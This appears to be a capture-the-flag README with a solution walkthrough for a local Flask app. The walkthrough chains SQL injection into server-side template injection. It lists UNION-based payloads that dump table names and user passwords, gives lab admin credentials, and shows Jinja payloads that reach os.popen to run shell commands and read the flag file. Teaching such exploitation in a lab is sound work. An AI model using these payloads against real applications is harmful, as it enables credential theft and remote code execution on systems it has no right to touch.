# Web Application Security Challenge: Chained Vulnerabilities

## Challenge Description
This challenge requires you to chain two critical web vulnerabilities to retrieve the flag:
1. **SQL Injection** in the search and login functionality
2. **Server-Side Template Injection (SSTI)** in the template preview feature

## Setup Instructions

### Prerequisites
- Python 3.6+
- pip (Python package manager)

### Installation
1. Clone this repository
2. Navigate to the challenge directory:
   ```bash
   cd web_challenge
   ```
3. Install the required dependencies:
   ```bash
   pip install -r requirements.txt
   ```
4. Run the application:
   ```bash
   python app.py
   ```
5. Access the application at: http://localhost:5000

## Challenge Walkthrough

### Part 1: SQL Injection

#### Step 1: Identify the Vulnerability
1. Visit the search page at `http://localhost:5000/search`
2. Try the following payload to test for SQL injection:
   ```
   ' OR '1'='1
   ```

![alt text](./assets/1.png)

#### Step 2: Extract Database Information
1. Determine the number of columns:
   ```
   ' UNION SELECT 1,2,3,4-- -
   ```

![alt text](./assets/2.png)

2. Get database version:
   ```
   ' UNION SELECT 1,sqlite_version(),3,4-- -
   ```
![alt text](./assets/3.png)

3. List all tables:
   ```
   ' UNION SELECT 1,name,3,4 FROM sqlite_master WHERE type='table'-- -
   ```

![alt text](./assets/4.png)

4. Extract user credentials:
   ```
   ' UNION SELECT id,username,password,4 FROM users-- -
   ```
![alt text](./assets/5.png)

## Part 2: Server-Side Template Injection (SSTI)

#### Step 1: Access the Template Preview
1. Log in using the admin credentials:
   - Username: `00xtrkh`
   - Password: `00xtrkh@@@!!!!!A`
2. Navigate to the Template Preview page

![alt text](./assets/6.png)


#### Step 2: Test for SSTI
1. Basic test:
   ```
   {{ 7*7 }}
   ```
   Should return `49` if vulnerable.

![alt text](./assets/7.png)

#### Step 3: Get Remote Code Execution
1. Find the index of `subprocess.Popen` (usually around 400)
2. Execute system commands:
   ```python
   {{"".__class__.__base__.__subclasses__()["80"].__init__.__globals__['sys'].modules['os'].popen('ls').read()}}
   ```

   ![alt text](./assets/8.png)

3. Read the flag:
   ```python
   {{"".__class__.__base__.__subclasses__()["80"].__init__.__globals__['sys'].modules['os'].popen('cat flag.txt').read()}}
   ```

![alt text](./assets/9.png)